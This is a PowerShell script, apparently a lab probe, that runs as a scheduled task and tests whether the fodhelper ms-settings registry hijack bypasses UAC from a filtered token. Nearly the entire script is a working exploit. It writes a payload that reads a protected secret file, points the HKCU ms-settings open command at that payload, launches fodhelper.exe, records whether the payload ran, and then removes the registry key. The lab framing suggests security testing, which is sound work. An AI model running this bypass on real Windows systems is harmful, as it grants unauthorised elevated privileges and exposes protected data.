# VSCT Lab — detached scheduled-task probe (runs as labadmin via Task Scheduler).
# Verifies (a) the task token is UAC-filtered (Medium) and (b) whether the
# fodhelper ms-settings hijack fires from this context. Writes everything to
# task-test.txt in the labadmin profile.
$ErrorActionPreference = 'Continue'
$out = 'C:\Users\labadmin\task-test.txt'
$pay = 'C:\Users\labadmin\vsct-payload.cmd'
$hproof = 'C:\Users\labadmin\vsct-payload-proof.txt'
Remove-Item $out, $hproof -ErrorAction SilentlyContinue

'== task context whoami (expect Medium + deny-only admin):' | Out-File $out -Encoding ascii
whoami /groups | Out-File $out -Append -Encoding ascii

$cmd = "whoami /groups > $hproof`r`ntype C:\vsct\protected\secret.txt >> $hproof"
Set-Content -Path $pay -Value $cmd -Encoding ASCII

$k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
New-Item -Path $k -Force | Out-Null
Set-ItemProperty -Path $k -Name '(Default)' -Value $pay
New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null

('== launching fodhelper at ' + (Get-Date).ToUniversalTime().ToString('HH:mm:ss')) |
  Out-File $out -Append -Encoding ascii
Start-Process 'C:\Windows\System32\fodhelper.exe'
Start-Sleep -Seconds 15

('== payload proof exists: ' + (Test-Path $hproof)) | Out-File $out -Append -Encoding ascii
if (Test-Path $hproof) { Get-Content $hproof | Out-File $out -Append -Encoding ascii }
('== fodhelper still running: ' + ((Get-Process fodhelper -ErrorAction SilentlyContinue) -ne $null)) |
  Out-File $out -Append -Encoding ascii

Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
'== task done' | Out-File $out -Append -Encoding ascii
